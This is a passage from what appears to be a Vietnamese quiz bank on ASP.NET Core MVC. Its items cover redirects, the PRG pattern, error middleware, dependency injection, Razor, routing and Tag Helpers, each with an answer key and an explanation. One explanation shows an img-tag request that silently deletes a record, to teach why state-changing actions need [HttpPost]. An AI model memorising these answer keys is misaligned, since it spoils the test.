    questionText: 'Trong một Action của ASP.NET Core MVC cần tạo đường dẫn chuyển hướng về Action `"Details"` của `"CoursesController"` kèm tham số định tuyến `id = 10` (sao cho kết quả chuyển hướng tới đúng URL `/Courses/Details/10`), câu lệnh C# nào dưới đây được viết ĐÚNG chuẩn?',
    options: [
      '`return RedirectToAction("Details", "Courses", new { id = 10 });`',
      '`return RedirectToAction("Details", "CoursesController", 10);`',
      '`return View("Courses", "Details", new { id = 10 });`',
      '`return RedirectToRoute("Details", "Courses", 10);`'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc cốt lõi của **`RedirectToAction`**:',
      '1. Trong **cùng Controller**: `return RedirectToAction("Details", new { id = 10 });`.',
      '2. Sang **Controller khác**: truyền `(actionName, controllerName, routeValues)` trong đó **`controllerName` LUÔN BỎ HẬU TỐ `"Controller"`** (`"Courses"`), và tham số truyền qua kiểu ẩn danh `new { id = 10 }`.',
      '✅ Giải thích đáp án đúng: `return RedirectToAction("Details", "Courses", new { id = 10 });` sinh đúng HTTP 302 tới `/Courses/Details/10`.',
      '⚠️ Bẫy rất hay mắc khi mới code MVC: Viết thừa chữ `"CoursesController"` làm đường dẫn nhảy sai sang `/CoursesController/Details` báo lỗi 404!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1235,
    questionText: 'Tại sao sau khi xử lý lưu biểu mẫu `POST /Orders/Create` thành công vào cơ sở dữ liệu trong ASP.NET MVC, chuẩn thiết kế Web luôn yêu cầu trả về `return RedirectToAction("Details", new { id = newOrder.Id });` (mẫu **Post/Redirect/Get — PRG**) thay vì trả trực tiếp `return View("Details", newOrder);` ngay tại kết quả của lệnh `POST`?',
    options: [
      'Để tránh lỗi gửi lặp lại gói tin `POST` tạo đơn hàng trùng lặp (**duplicate submission**) khi người dùng nhấn phím **`F5` (Refresh)** tải lại trình duyệt.',
      'Vì phương thức `return View(...)` bị cấm gọi bên trong một Action có gắn thuộc tính `[HttpPost]` và sẽ gây lỗi biên dịch mã nguồn C#.',
      'Vì `RedirectToAction` giúp bỏ qua việc gọi `db.SaveChanges()` mà dữ liệu đơn hàng vẫn tự động được lưu xuống máy chủ SQL Server.',
      'Vì phương thức `return View(...)` không có khả năng hiển thị mã đơn hàng vừa tạo mới lên màn hình giao diện HTML của người dùng.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức thiết kế Web cốt lõi (**PRG Pattern — Post / Redirect / Get**):',
      '- Nếu kết thúc Action `[HttpPost]` thành công bằng `return View(...)` (HTTP 200), request cuối cùng của tab trình duyệt vẫn là `POST`. Người dùng bấm `F5` sẽ gửi lặp lại gói tin `POST` gây nhân đôi đơn hàng / trừ tiền hai lần!',
      '- Chuyển hướng `RedirectToAction` (HTTP 302) đưa trình duyệt sang yêu cầu `GET` an toàn có thể nhấn `F5` hay chia sẻ link thoải mái.',
      '✅ Giải thích đáp án đúng: Công thức vàng của mọi Action `[HttpPost]` trong MVC: **Lỗi Validation → `return View(model)`; Lưu thành công → `return RedirectToAction(...)`**!',
      '⚠️ Mẹo đi kèm: Muốn gửi thông báo `"Đặt hàng thành công!"` đi xuyên qua lệnh `RedirectToAction` của mẫu PRG, hãy đặt thông báo đó vào **`TempData`**!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1230,
    questionText: 'Khi ứng dụng ASP.NET Core MVC chạy ở môi trường Sản xuất (`ASPNETCORE_ENVIRONMENT = "Production"`) khác với môi trường Phát triển (`"Development"`), middleware xử lý lỗi nào nên được cấu hình ở đầu Pipeline trong `Program.cs` để tránh làm lộ mã nguồn và dấu vết ngăn xếp (`StackTrace`) nhạy cảm ra màn hình người dùng cuối khi có sự cố?',
    options: [
      'Ở `Development` dùng `UseDeveloperExceptionPage()`, còn ở `Production` dùng **`app.UseExceptionHandler("/Home/Error")`** đặt ở đầu Pipeline kèm `UseHsts()`.',
      'Luôn bật cứng `app.UseDeveloperExceptionPage()` trên cả môi trường Production để khách hàng ngoài Internet đọc được chuỗi kết nối SQL Server và dòng code bị lỗi.',
      'Tắt hoàn toàn mọi cơ chế xử lý lỗi ở Production để khi có một người dùng gặp lỗi thì toàn bộ tiến trình máy chủ Web tự tắt nguồn.',
      'Đặt `app.UseExceptionHandler` ở dòng cuối cùng phía sau `MapControllerRoute` ở đáy tệp khởi động `Program.cs`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Quản lý môi trường & Xử lý ngoại lệ tập trung trong ASP.NET Core MVC):',
      '- `app.Environment.IsDevelopment()` kiểm tra biến môi trường `ASPNETCORE_ENVIRONMENT`.',
      '- **`UseDeveloperExceptionPage()`**: hiển thị trang chẩn đoán chi tiết — **chỉ dành riêng cho lập trình viên lúc Dev**, tuyệt đối không phơi ra Production!',
      '- **`app.UseExceptionHandler("/Home/Error")`**: bọc `try-catch` quanh toàn bộ pipeline phía sau, ghi log vào `ILogger` và hiển thị giao diện `Error.cshtml` lịch sự cho người dùng.',
      '✅ Giải thích đáp án đúng: Nhớ vị trí của `UseExceptionHandler` luôn ở **đầu ống (outermost middleware)**.',
      '⚠️ Bẫy thường gặp: Đặt `UseExceptionHandler` ở cuối ống phía sau `MapControllerRoute` sẽ khiến nó không bao giờ bắt được ngoại lệ ném ra từ các Controller!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1225,
    questionText: 'Trong ASP.NET Core MVC, để tiêm (inject) một dịch vụ nghiệp vụ `IStudentService` và ngữ cảnh dữ liệu `AppDbContext` vào trong lớp `StudentController`, phương thức tiêm phụ thuộc chuẩn mực và được khuyến nghị nhất là gì?',
    options: [
      '**Constructor Injection**: khai báo trường `private readonly` và nhận phụ thuộc qua tham số hàm dựng `public StudentController(IStudentService service, AppDbContext db)`.',
      'Bên trong từng Action Method luôn tự gọi toán tử `new StudentService(new AppDbContext())` bằng chuỗi kết nối cứng để gắn chặt cứng các lớp vào nhau.',
      'Khai báo `public static AppDbContext GlobalDb = new AppDbContext();` trong tệp `Program.cs` để mọi Controller truy cập biến tĩnh toàn cục.',
      'Bắt buộc người dùng trình duyệt phải truyền chuỗi tên lớp dịch vụ thông qua Query String trên thanh địa chỉ URL.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (**Dependency Injection & Inversion of Control — IoC** tích hợp sẵn từ gốc trong ASP.NET Core):',
      '- Thay vì `StudentController` tự `new` phụ thuộc cấp thấp, Controller chỉ khai báo phụ thuộc vào giao diện (`IStudentService`) ngay trên **Constructor** để DI Container tự khởi tạo và truyền vào theo từng HTTP Request.',
      '✅ Giải thích đáp án đúng: **Constructor Injection** lưu vào trường `private readonly` là chuẩn thiết kế số 1 trong ASP.NET Core MVC.',
      '⚠️ Lỗi rất hay gặp khi quên đăng ký DI: Nếu đã viết tham số `IStudentService` trên Constructor của Controller mà quên gọi `builder.Services.AddScoped<IStudentService, StudentService>();` trong `Program.cs`, khi mở trang sẽ báo lỗi `InvalidOperationException: Unable to resolve service for type...`!'
    ].join('\n')
  },

  // ==================== EASY (23 câu) ====================
  {
    difficulty: 'easy',
    difficultyRating: 1150,
    questionText: 'Ba chữ cái viết tắt **`M – V – C`** trong mô hình kiến trúc ứng dụng Web **ASP.NET MVC** lần lượt đại diện cho ba thành phần nào?',
    options: [
      '**Model** (Mô hình dữ liệu) – **View** (Giao diện hiển thị) – **Controller** (Bộ điều khiển).',
      '**Main** (Hàm chính) – **Variable** (Biến cục bộ) – **Class** (Lớp đối tượng hướng dữ liệu).',
      '**Memory** (Bộ nhớ) – **Virtual** (Máy ảo thực thi) – **Compiler** (Trình biên dịch mã máy).',
      '**Microsoft** (Tập đoàn) – **Visual** (Trực quan hóa) – **Code** (Mã nguồn chương trình).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: **MVC** là viết tắt của **Model – View – Controller**, mẫu kiến trúc phần mềm kinh điển tách ứng dụng Web thành 3 thành phần có trách nhiệm độc lập rõ ràng.',
      '✅ Giải thích đáp án đúng: `M` = **Model**, `V` = **View**, `C` = **Controller**.',
      '⚠️ Mẹo nhớ luồng đi cơ bản: Trình duyệt gửi HTTP Request → gặp **Controller** đầu tiên (qua Routing) → Controller làm việc với **Model** → Controller chọn **View** và truyền Model sang → **View** render HTML trả HTTP Response về trình duyệt!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1145,
    questionText: 'Các tập tin giao diện View sử dụng **Razor View Engine** viết bằng ngôn ngữ C# trong dự án ASP.NET MVC / ASP.NET Core MVC có phần mở rộng tập tin (file extension) là gì?',
    options: [
      'Phần mở rộng **`.cshtml`** (C# HTML).',
      'Phần mở rộng `.aspx` (trang ASP.NET Web Forms cổ điển).',
      'Phần mở rộng `.WinForm` (không tồn tại).',
      'Phần mở rộng `.sql` (tập tin kịch bản truy vấn cơ sở dữ liệu).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: **Razor** là công cụ kết xuất giao diện (View Engine) chuẩn của ASP.NET MVC cho phép nhúng mượt mà mã C# vào bên trong đánh dấu HTML. Tập tin Razor dùng với C# luôn có đuôi là **`.cshtml`** (còn dùng với VB.NET có đuôi `.vbhtml`).',
      '✅ Giải thích đáp án đúng: Giao diện Razor C# có phần mở rộng **`.cshtml`**.',
      '⚠️ Lưu ý: Trình duyệt của người dùng KHÔNG bao giờ tải trực tiếp tệp `.cshtml`; Razor View Engine trên Server biên dịch và chạy `.cshtml` để xuất ra mã **HTML thuần** gửi về trình duyệt.'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1140,
    questionText: 'Trong cú pháp của **Razor View Engine** (`.cshtml`), ký tự đặc biệt nào được sử dụng để chuyển đổi từ ngữ cảnh đánh dấu HTML sang biểu thức hoặc khối lệnh mã C#?',
    options: [
      'Ký tự **`@`** (ví dụ `@Model.Name`, `@if (...)`, `@{ ... }`).',
      'Ký tự `$` đứng độc lập (cú pháp của biến PHP hoặc jQuery).',
      'Cặp thẻ `<?php ... ?>` (cú pháp riêng của ngôn ngữ PHP).',
      'Ký tự `#` đặt ở đầu mỗi dòng đánh dấu giao diện HTML.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: Ký tự **`@`** là dấu hiệu nhận diện đặc trưng của **Razor Syntax**:',
      '- Biểu thức nội tuyến: `<p>Xin chào @Model.Name</p>` hoặc biểu thức phức tạp bọc ngoặc tròn `@(Model.Price * 1.1m)`.',
      '- Khối mã C# nhiều dòng: `@{ var title = "Trang chủ"; int count = 5; }`.',
      '- Cấu trúc điều khiển: `@if (...)`, `@foreach (...)`, `@switch (...)`, `@using (...)`.',
      '✅ Giải thích đáp án đúng: Ký tự chuyển sang C# trong Razor là **`@`**.',
      '⚠️ Lưu ý đúng lời dặn trong bài giảng: Nếu trên `.cshtml` gõ `ViewBag.Message` mà quên dấu `@` phía trước thì trình duyệt chỉ in ra dòng chữ tĩnh `"ViewBag.Message"` chứ không lấy giá trị biến!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1135,
    questionText: 'Theo quy ước đặt tên bắt buộc mặc định trong ASP.NET MVC, nếu bạn muốn tạo một Controller phục vụ các đường dẫn bắt đầu bằng `/Student/...` (ví dụ `/Student/Index`, `/Student/Create`), lớp Controller C# đó nên được đặt tên là gì và nằm trong thư mục nào?',
    options: [
      'Đặt tên lớp là **`StudentController`** kế thừa từ `Controller` và đặt trong thư mục **`Controllers/`**.',
      'Đặt tên lớp là `StudentView` kế thừa từ `RazorPage` và đặt trong thư mục tài nguyên tĩnh `wwwroot/js/`.',
      'Đặt tên lớp là `Controller_Student` không hậu tố và đặt bên trong thư mục lịch sử CSDL `Migrations/`.',
      'Đặt tên lớp là `StudentForm` kế thừa từ lớp cửa sổ `System.Windows.Forms.Form` trên ứng dụng Desktop.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: Theo quy ước chuẩn của ASP.NET MVC:',
      '- Mọi lớp Controller được đặt trong thư mục **`Controllers/`**, kế thừa từ lớp `Microsoft.AspNetCore.Mvc.Controller` và kết thúc bằng hậu tố **`Controller`** (`HomeController`, `StudentController`).',
      '- Khi khớp URL, bộ định tuyến tự động cắt bỏ chữ `Controller` ở đuôi: `StudentController` ↔ phân đoạn URL `/Student/...`!',
      '✅ Giải thích đáp án đúng: **`StudentController`** trong thư mục **`Controllers/`**.',
      '⚠️ Bẫy đối xứng với thư mục `Views`: Lớp C# mang tên `StudentController` (CÓ chữ `Controller`), nhưng thư mục chứa View tương ứng trong `Views/` phải đặt tên là **`Views/Student/`** (BỎ chữ `Controller` đi)!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1130,
    questionText: 'Với mẫu định tuyến quy ước mặc định của ASP.NET MVC là `"{controller=Home}/{action=Index}/{id?}"`, khi người dùng mở trình duyệt truy cập vào đúng địa chỉ gốc của trang web là `"https://example.com/"` (không gõ thêm đường dẫn nào phía sau), Controller và Action nào sẽ được gọi thực thi?',
    options: [
      'Gọi phương thức **`Index()`** của lớp **`HomeController`** với tham số tùy chọn `id` để trống.',
      'Trả về lỗi **HTTP 404 Not Found** vì người dùng chưa gõ rõ chữ `/Home/Index` trên thanh địa chỉ.',
      'Gọi phương thức `Main()` của lớp `Program` để in cửa sổ dòng lệnh đen trắng ra trình duyệt.',
      'Tự động chuyển hướng cưỡng bức sang mở trang `Login()` của lớp quản trị `AdminController`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Giải phẫu mẫu định tuyến mặc định kinh điển **`"{controller=Home}/{action=Index}/{id?}"`**:',
      '- `{controller=Home}`: nếu URL thiếu phân đoạn 1, giá trị mặc định của `controller` là **`Home`** (`HomeController`).',
      '- `{action=Index}`: nếu URL thiếu phân đoạn 2, giá trị mặc định của `action` là **`Index`** (`Index()`).',
      '- `{id?}`: dấu chấm hỏi **`?`** ở cuối chỉ ra tham số phân đoạn 3 `id` là **tùy chọn (optional)**!',
      '✅ Giải thích đáp án đúng: Truy cập `/` (hoặc `/Home`, hoặc `/Home/Index`) đều khớp và triệu gọi **`HomeController.Index()`**.',
      '⚠️ Mẹo tùy biến trang mặc định: Nếu đồ án của bạn muốn vừa mở web `/` là vào thẳng trang danh sách sản phẩm `ProductController.Catalog()`, chỉ cần sửa mẫu default thành `"{controller=Product}/{action=Catalog}/{id?}"`!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1125,
    questionText: 'Trong tệp bố cục dùng chung `Views/Shared/_Layout.cshtml` của ứng dụng ASP.NET MVC, lời gọi phương thức Razor nào bắt buộc phải xuất hiện đúng 1 lần để đánh dấu vị trí sẽ chèn nội dung chính của từng trang View con (`Index.cshtml`, `Details.cshtml`...) vào khung giao diện?',
    options: [
      'Phương thức **`@RenderBody()`**.',
      'Phương thức `@RenderHeaderOnly()`.',
      'Phương thức `@ExecuteNonQuery()`.',
      'Phương thức `@SaveChanges()`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: Tệp `_Layout.cshtml` đóng vai trò tương tự Master Page, giữ cố định khung HTML, `<head>`, Navbar và Footer. Vị trí đặt **`@RenderBody()`** ở phần `<main>` chính là nơi Razor lắp ghép nội dung của từng trang View con vào.',
      '✅ Giải thích đáp án đúng: Mỗi tệp Layout bắt buộc phải gọi **`@RenderBody()`** đúng 1 lần duy nhất.',
      '⚠️ Lưu ý bẫy thi: Nếu trong `_Layout.cshtml` quên gọi `@RenderBody()` (hoặc gọi `@RenderBody()` 2 lần), Razor sẽ ném ngoại lệ `InvalidOperationException`!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1120,
    questionText: 'Giao diện chuẩn phổ biến nhất được dùng làm kiểu trả về cho các phương thức Action trong Controller của ASP.NET Core MVC (cho phép Action linh hoạt trả về `View()`, `RedirectToAction()`, `NotFound()`, `Json()` hay `BadRequest()` trong cùng một phương thức) là giao diện nào?',
    options: [
      'Giao diện **`IActionResult`** (hoặc **`Task<IActionResult>`** cho Action bất đồng bộ).',
      'Giao diện `IDisposable` (dùng để thu hồi và giải phóng tài nguyên ngoại vi).',
      'Giao diện `IEnumerable` (dùng để cung cấp bộ lặp duyệt qua danh sách phần tử).',
      'Lớp `SqlDataReader` (luồng con trỏ đọc dữ liệu tuần tự một chiều của ADO.NET).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: Trong ASP.NET Core MVC, mọi kết quả phản hồi HTTP (`ViewResult`, `RedirectToActionResult`, `JsonResult`, `NotFoundResult`, `FileResult`, `ContentResult`...) đều cài đặt chung giao diện **`IActionResult`** (kế thừa từ lớp `ActionResult` trong MVC 5).',
      '✅ Giải thích đáp án đúng: Khai báo `public IActionResult Details(int? id)` hoặc `public async Task<IActionResult> Details(int? id)` cho phép trả linh hoạt `BadRequest()`, `NotFound()`, `View(student)` trong cùng 1 phương thức.',
      '⚠️ Bẫy bất đồng bộ: Khi Action có từ khóa `async`, kiểu trả về phải bọc trong **`Task<IActionResult>`** (tuyệt đối không viết `async void` cho MVC Action!).'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1115,
    questionText: 'Khi một Action trong ASP.NET Core MVC tra cứu sinh viên theo `id` truyền trên URL (`var sv = await _db.Students.FindAsync(id);`) nhưng kết quả trả về `sv == null` (mã sinh viên không tồn tại), phương thức trợ giúp nào trên `Controller` nên được trả về để báo đúng mã chuẩn **HTTP 404**?',
    options: [
      'Gọi **`return NotFound();`** (trên ASP.NET MVC 5 cũ gọi là `return HttpNotFound();`).',
      'Gọi `return Ok();` (trả về mã thành công HTTP 200 làm phía client tưởng bản ghi tồn tại!).',
      'Cứ truyền thẳng `sv` đang `null` xuống `return View(sv);` để trang `.cshtml` nổ lỗi sập 500 `NullReferenceException` khi đọc `@Model.Name`.',
      'Gọi `Application.Exit();` để tắt toàn bộ máy chủ Web.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Các mã trạng thái HTTP (HTTP Status Codes) và Helper Method tương ứng trong ASP.NET Core MVC cần thuộc:',
      '- **200 OK**: `Ok(data)` hoặc `View(model)` thành công.',
      '- **302 Found (Redirect)**: `RedirectToAction(...)` / `Redirect(...)`.',
      '- **400 Bad Request**: `BadRequest()` — yêu cầu thiếu tham số hoặc dữ liệu đầu vào sai quy cách.',
      '- **401 Unauthorized**: `Unauthorized()` — chưa xác thực đăng nhập.',
      '- **403 Forbidden**: `Forbid()` — đã đăng nhập nhưng không đủ quyền hạn.',
      '- **404 Not Found**: **`NotFound()`** (MVC 5: **`HttpNotFound()`**) — không tìm thấy tài nguyên theo ID.',
      '✅ Giải thích đáp án đúng: Không tìm thấy bản ghi theo `id` luôn trả **`return NotFound();`**!',
      '⚠️ Bẫy thực hành: Quên kiểm tra `if (sv == null) return NotFound();` mà truyền thẳng `null` xuống `View(sv)` sẽ làm sập trang với lỗi HTTP 500 `NullReferenceException`!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1110,
    questionText: 'Thuộc tính chọn động từ HTTP (HTTP Verb Attribute) nào được đặt phía trên một phương thức Action trong Controller để giới hạn rằng Action đó CHỈ chấp nhận xử lý khi trình duyệt gửi biểu mẫu bằng phương thức **`POST`** (không thể kích hoạt bằng cách gõ thẳng URL `GET` trên thanh địa chỉ)?',
    options: [
      'Thuộc tính **`[HttpPost]`**.',
      'Thuộc tính `[HttpGet]`.',
      'Thuộc tính `[Key]`.',
      'Thuộc tính `[NotMapped]`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: Các Action thay đổi trạng thái dữ liệu (Thêm mới, Cập nhật, Xóa, Đăng nhập, Đăng xuất, Thanh toán) **bắt buộc phải giới hạn bằng `[HttpPost]`** (hoặc `[HttpPut]`, `[HttpDelete]` đối với REST API). Nếu một Action xóa dữ liệu mà quên gắn `[HttpPost]` (mặc định nhận cả `GET`!), chỉ cần trình duyệt tải trước link (prefetch) hoặc ai đó gửi thẻ `<img src="/Students/Delete/5">` là bản ghi bị xóa mất ngay!',
      '✅ Giải thích đáp án đúng: Giới hạn chỉ nhận yêu cầu `POST` dùng **`[HttpPost]`**.',
      '⚠️ Lưu ý: Nếu một Action không gắn bất kỳ verb attribute nào (`[HttpGet]`, `[HttpPost]`...), mặc định nó sẽ chấp nhận yêu cầu `GET` (và các động từ HTTP khác nếu không có bản nạp chồng chặn lại).'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1105,
    questionText: 'Trong ASP.NET MVC, cơ chế tự động ánh xạ các giá trị dữ liệu gửi lên từ HTTP Request (Form inputs, Route segments `{id}`, Query string `?page=2`) vào thẳng các tham số kiểu C# (`int id`, `string keyword`, hoặc đối tượng `StudentViewModel`) của phương thức Action được gọi là gì?',
    options: [
      '**Model Binding** (Cơ chế Ràng buộc mô hình).',
      '**Garbage Collection** (Cơ chế Thu gom rác bộ nhớ).',
      '**Lazy Loading** (Cơ chế Nạp trễ quan hệ của ORM).',
      '**Boxing Conversion** (Cơ chế Đóng hộp kiểu giá trị).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: Nhờ **Model Binding**, bạn không còn phải viết hàng chục dòng lặp đi lặp lại kiểu `int id = int.Parse(Request.Query["id"]); string name = Request.Form["FullName"];` như thời Web cổ điển nữa — MVC tự động tìm theo tên (case-insensitive), chuyển đổi kiểu dữ liệu và khởi tạo trọn vẹn cả đối tượng lồng nhau `StudentViewModel` truyền sẵn vào tham số hàm Action!',
      '✅ Giải thích đáp án đúng: Quá trình ánh xạ dữ liệu HTTP Request → tham số C# của Action gọi là **Model Binding**.',
      '⚠️ Điều kiện để Model Binding gán được vào thuộc tính của lớp ViewModel: Các thuộc tính trên ViewModel phải có **`public` getter và setter (`{ get; set; }`)** và lớp ViewModel có hàm dựng không tham số!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1100,
    questionText: 'Data Annotation nào trong `System.ComponentModel.DataAnnotations` khi gắn lên thuộc tính `public string FullName { get; set; }` của ViewModel dùng để quy định nhãn văn bản tiếng Việt thân thiện `"Họ và tên sinh viên"` hiển thị tự động trong thẻ `<label asp-for="FullName"></label>` hoặc `@Html.DisplayNameFor(...)` trên Razor View?',
    options: [
      'Thuộc tính **`[Display(Name = "Họ và tên sinh viên")]`**.',
      'Thuộc tính `[Column("Họ và tên sinh viên")]`.',
      'Thuộc tính `[Table("Họ và tên sinh viên")]`.',
      'Thuộc tính `[Compare("Họ và tên sinh viên")]`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: Nếu không gắn gì, `<label asp-for="FullName"></label>` sẽ in nguyên tên biến tiếng Anh viết dính liền `"FullName"`. Khi gắn **`[Display(Name = "Họ và tên sinh viên")]`** (hoặc `[DisplayName("...")]`), mọi thẻ `<label asp-for="FullName">`, `@Html.DisplayNameFor(...)` và thông báo lỗi `{0}` đều hiển thị tiếng Việt chuẩn đẹp!',
      '✅ Giải thích đáp án đúng: Định nghĩa nhãn hiển thị trên UI dùng **`[Display(Name = "...")]`**.',
      '⚠️ Phân biệt với EF Code First: `[Column("...")]` và `[Table("...")]` đổi tên cột/bảng vật lý dưới SQL Server, hoàn toàn không đổi nhãn `<label>` trên giao diện MVC!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1095,
    questionText: 'Trong ASP.NET Core MVC sử dụng Tag Helpers, đoạn mã HTML + Tag Helper nào tạo ra một đường dẫn siêu liên kết `<a>` trỏ chính xác tới Action `Details` của `ProductController` kèm tham số `id = 7` (sinh ra `<a href="/Product/Details/7">Xem chi tiết</a>`)?',
    options: [
      '`<a asp-controller="Product" asp-action="Details" asp-route-id="7">Xem chi tiết</a>`',
      '`<a controller="ProductController" action="Details" route-id="7">Xem chi tiết</a>`',
      '`<a asp-table="Product" asp-column="Details" asp-primary-key="7">Xem chi tiết</a>`',
      '`<a asp-for="Product.Details" asp-value="7">Xem chi tiết</a>`'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc cực dễ nhớ của **Anchor Tag Helper (`<a>`)** trong ASP.NET Core MVC:',
      '- **`asp-controller="Product"`**: tên Controller (bỏ chữ `Controller`).',
      '- **`asp-action="Details"`**: tên Action method.',
      '- **`asp-route-<TenThamSo>="GiaTri"`**: truyền bất kỳ tham số route/query nào! Ví dụ tham số tên `id` → viết **`asp-route-id="7"`**.',
      '✅ Giải thích đáp án đúng: Anchor Tag Helper tự động tra bảng Routing để sinh thuộc tính `href="/Product/Details/7"` chuẩn xác.',
      '⚠️ Bẫy thường gặp: Quên tiền tố `asp-` (viết `controller="..."`) hoặc truyền dư hậu tố `ProductController` sẽ khiến liên kết sinh sai hoặc không có `href`!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1090,
    questionText: 'Tương đương với thẻ Anchor Tag Helper ở câu trước, nếu dự án sử dụng cú pháp **HTML Helper** truyền thống của Razor (phổ biến trong cả ASP.NET MVC 5 lẫn ASP.NET Core MVC), lời gọi phương thức nào sinh ra thẻ liên kết `<a href="/Product/Details/7">Xem chi tiết</a>`?',
    options: [
      '`@Html.ActionLink("Xem chi tiết", "Details", "Product", new { id = 7 }, null)`',
      '`@Html.TextBox("Xem chi tiết", "Details", "Product")` (sinh ra ô nhập liệu `<input type="text">`).',
      '`@Html.CheckBox("Xem chi tiết")` (sinh ra ô tích chọn `<input type="checkbox">`).',
      '`@Html.Raw("Product", "Details", 7)` (hàm `Html.Raw` chỉ nhận đúng 1 chuỗi HTML).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Thứ tự tham số rất hay hỏi thi của **`@Html.ActionLink`**):',
      '- Bản 2 tham số (cùng Controller hiện tại): `@Html.ActionLink(linkText: "Danh sách", actionName: "Index")`.',
      '- Bản 3 tham số (khác Controller): `@Html.ActionLink(linkText: "Trang chủ", actionName: "Index", controllerName: "Home")`.',
      '- Bản 5 tham số (có cả `routeValues` và `htmlAttributes`): **`@Html.ActionLink("Xem chi tiết", "Details", "Product", new { id = 7 }, new { @class = "btn btn-sm btn-primary" })`**!',
      '✅ Giải thích đáp án đúng: Luôn nhớ tham số **đầu tiên** của `Html.ActionLink` là **chữ hiển thị của đường link (`linkText`)**, tham số **thứ hai** mới là **`actionName`**, và tham số **thứ ba** là **`controllerName`**!',
      '⚠️ Bẫy kinh điển của `Html.ActionLink`: Nếu gọi bản 4 tham số `@Html.ActionLink("Xem", "Details", new { id = 7 }, null)` thì đúng cho cùng Controller; nhưng nếu gọi 4 tham số với `"Product"` ở vị trí thứ 3 kèm `new { id = 7 }` ở vị trí thứ 4 mà thiếu `null` thứ 5, C# sẽ nhầm `"Product"` là `routeValues` và `new { id = 7 }` là `htmlAttributes`! Vì vậy khi truyền cả `controllerName` và `routeValues`, luôn truyền đủ 5 tham số (tham số cuối `htmlAttributes` để `null` hoặc `new { @class = "..." }`)!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1085,
    questionText: 'Trong tệp khởi động `Program.cs` của một ứng dụng **ASP.NET Core MVC** chuẩn (.NET 6 / 8 / 10+), phương thức nào trên `builder.Services` cần được gọi để đăng ký trọn bộ dịch vụ cho cả **Controllers** lẫn **Razor Views** vào Dependency Injection Container?',
    options: [
      'Gọi **`builder.Services.AddControllersWithViews();`**.',
      'Gọi `builder.Services.AddControllers();` (chỉ hỗ trợ API JSON).',
      'Gọi `Application.EnableVisualStyles();` (dành cho WinForms).',
      'Gọi `Console.ReadKey();` (dành cho ứng dụng dòng lệnh).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Phân biệt rõ 3 hàm đăng ký dịch vụ Web trong `Program.cs` của ASP.NET Core:',
      '1. **`builder.Services.AddControllersWithViews();`**: chuẩn cho dự án **ASP.NET Core MVC** (hỗ trợ đầy đủ Controllers, Model Binding, Filters, Anti-forgery VÀ Razor View Engine `.cshtml`, Tag Helpers, `TempData`)!',
      '2. `builder.Services.AddControllers();`: chuẩn cho dự án thuần **RESTful Web API** (bỏ phần Razor View Engine cho nhẹ).',
      '3. `builder.Services.AddRazorPages();`: dành cho mô hình Razor Pages.',
      '✅ Giải thích đáp án đúng: Dự án MVC có giao diện View luôn đăng ký bằng **`AddControllersWithViews()`**.',
      '⚠️ Bẫy thường gặp: Tạo project từ template Web API (`AddControllers()`) rồi thêm file `.cshtml` và gọi `return View()` sẽ bị lỗi thiếu dịch vụ View Engine nếu chưa đổi lên `AddControllersWithViews()`!'
    ].join('\n')
  },
  {
    difficulty: 'easy',
    difficultyRating: 1080,
    questionText: 'Trong một Action của ASP.NET MVC Controller, khi người dùng nhấn nút "Tải báo cáo PDF" và bạn muốn trả về một tập tin từ mảng `byte[] pdfBytes` để trình duyệt tải xuống máy với tên `"BaoCao.pdf"`, phương thức trợ giúp nào trên `Controller` được sử dụng?',
    options: [
      'Gọi **`return File(pdfBytes, "application/pdf", "BaoCao.pdf");`**.',
      'Gọi `return Json(pdfBytes, "application/pdf", "BaoCao.pdf");`.',
      'Gọi `return NotFound("BaoCao.pdf");` với mảng byte đính kèm.',
      'Gọi `return RedirectToAction("BaoCao.pdf");` trên Controller.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi: Phương thức **`File(...)`** trên `Controller` hỗ trợ trả về tập tin từ mảng `byte[]` (`FileContentResult`), từ luồng `Stream` (`FileStreamResult`), hoặc từ đường dẫn trong `wwwroot` (`VirtualFileResult`):',
